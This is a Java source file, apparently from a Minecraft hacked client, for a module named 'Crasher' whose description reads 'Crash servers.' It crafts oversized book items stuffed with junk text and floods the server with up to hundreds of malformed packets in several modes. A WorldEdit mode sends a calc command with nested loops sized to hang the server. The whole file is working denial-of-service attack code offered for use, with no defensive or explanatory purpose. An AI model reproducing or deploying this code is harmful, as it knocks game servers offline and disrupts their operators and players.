package intent.zeroday.module.impl.zerodays;

import intent.zeroday.ZeroDayClient;
import intent.zeroday.module.Category;
import intent.zeroday.module.Module;
import intent.zeroday.module.Module$StateType;
import intent.zeroday.setting.impl.BooleanSetting;
import intent.zeroday.setting.impl.ModeSetting;
import intent.zeroday.setting.impl.NumberSetting;
import io.netty.buffer.Unpooled;
import java.util.Random;
import net.minecraft.init.Items;
import net.minecraft.item.ItemStack;
import net.minecraft.nbt.NBTTagCompound;
import net.minecraft.nbt.NBTTagList;
import net.minecraft.nbt.NBTTagString;
import net.minecraft.network.PacketBuffer;
import net.minecraft.network.play.client.C08PacketPlayerBlockPlacement;
import net.minecraft.network.play.client.C0EPacketClickWindow;
import net.minecraft.network.play.client.C10PacketCreativeInventoryAction;
import net.minecraft.network.play.client.C17PacketCustomPayload;
import net.minecraft.util.BlockPos;

public final class Crasher extends Module {
   public transient ModeSetting writableSetting;
   public static boolean activeState;
   public transient ModeSetting worldEditSetting;
   public transient BooleanSetting autoDisableSetting;
   public transient NumberSetting packetsSetting;

   @Override
   public void updateState() {
      
      
      
      
      
      
      
      
      
      
      if (this.isEnabled()) {
         if (mc.thePlayer.ticksExisted < 20 && this.autoDisableSetting.isActive()) {
            this.toggle();
         } else if (!this.worldEditSetting.getMode().equals("WorldEdit")) {
            ItemStack stack = new ItemStack(this.writableSetting.getMode().equals("Written") ? Items.written_book : Items.writable_book);
            
            String username = mc.getSession().getUsername();
            
            String str = "Title";
            
            
            String str2 = "wveb54yn4y6y6hy6hb54yb5436by5346y3b4yb343yb453by45b34y5by34yb543yb54y5 h3y4h97,i567yb64t5vr2c43rc434v432tvt4tvybn4n6n57u6u57m6m6678mi68,867,79o,o97o,978iun7yb65453v4tyv34t4t3c2cc423rc334tcvtvt43tv45tvt5t5v43tv5345tv43tv5355vt5t3tv5t533v5t45tv43vt4355t54fwveb54yn4y6y6hy6hb54yb5436by5346y3b4yb343yb453by45b34y5by34yb543yb54y5 h3y4h97,i567yb64t5vr2c43rc434v432tvt4tvybn4n6n57u6u57m6m6678mi68,867,79o,o97o,978iun7yb65453v4tyv34t4t3c2cc423rc334tcvtvt43tv45tvt5t5v43tv5345tv43tv5355vt5t3tv5t533v5t45tv43vt4355t54fwveb54yn4y6y6hy6hb54yb5436by5346y3b4yb343yb453by45b34y5by34yb543yb54y5 h3y4h97,i567yb64t5";
            NBTTagCompound nbtTagCompound = new NBTTagCompound();
            NBTTagList nbtTagList = new NBTTagList();

            for (int idx = 0; idx < 50; idx++) {
               NBTTagString nbtTagString = new NBTTagString(str2);
               nbtTagList.appendTag(nbtTagString);
            }

            nbtTagCompound.setString("author", username);
            nbtTagCompound.setString("title", str);
            nbtTagCompound.setTag("pages", nbtTagList);
            if (stack.hasTagCompound()) {
               stack.getTagCompound().setTag("pages", nbtTagList);
            } else {
               stack.setTagInfo("pages", nbtTagList);
            }

            String str3 = new Random().nextBoolean() ? "MC|BSign" : "MC|BEdit";
            stack.setTagCompound(nbtTagCompound);
            PacketBuffer packetBuffer = new PacketBuffer(Unpooled.buffer());
            packetBuffer.writeItemStackToBuffer(stack);

            for (int idx2 = 0; idx2 < this.packetsSetting.coordVal4; idx2++) {
               label71: {
                  label70: {
                     label69: {
                        String mode;
                        switch ((mode = this.worldEditSetting.getMode()).hashCode()) {
                           case -1703884784:
                              if (!mode.equals("Window")) {
                                 break label71;
                              }
                              break label69;
                           case 77195495:
                              if (!mode.equals("Place")) {
                                 break label71;
                              }
                              break label70;
                           case 1885066191:
                              if (!mode.equals("Creative")) {
                                 break label71;
                              }
                              break;
                           case 2029746065:
                              if (mode.equals("Custom")) {
                                 mc.thePlayer.sendQueue.addToSendQueueSilent(new C17PacketCustomPayload(str3, packetBuffer));
                                 break;
                              }
                           default:
                              break label71;
                        }

                        mc.thePlayer.sendQueue.addToSendQueueSilent(new C10PacketCreativeInventoryAction(36, stack));
                     }

                     mc.thePlayer.sendQueue.addToSendQueueSilent(new C0EPacketClickWindow(0, 0, 0, 0, stack, (short)0));
                  }

                  mc.thePlayer.sendQueue.addToSendQueueSilent(new C08PacketPlayerBlockPlacement(BlockPos.ORIGIN, 255, stack, 0.0F, 0.0F, 0.0F));
               }

               this.resetState2();
            }

            if (this.autoDisableSetting.isActive()) {
               this.toggle();
            }
         }
      }
   }

   @Override
   public void onDisable() {
      activeState = false;
   }

   @Override
   public void onEnable() {
      
      activeState = true;
      if (this.worldEditSetting.getMode().equals("WorldEdit")) {
         ZeroDayClient.updateString("//calc for(i=0;i<256;i++){for(a=0;a<256;a++){for(b=0;b<256;b++){for(c=0;c<256;c++){}}}}");
         this.resetState2();
      }
   }

   public Crasher() {
      super("Crasher", "Crash servers.", 0, -16640, Category.ZERODAYS);
      
      
      
      this.autoDisableSetting = new BooleanSetting("AutoDisable", true, this);
      this.packetsSetting = new NumberSetting("Packets", 100.0, 10.0, 500.0, 10.0, this);
      this.writableSetting = new ModeSetting("Item", this, "Written", "Writable");
      this.worldEditSetting = new ModeSetting("Mode", this, "Custom", "Creative", "Window", "Place", "WorldEdit");
      this.updateModuleStateTypeArray(Module$StateType.NONE);
      this.updateState13();
   }
}
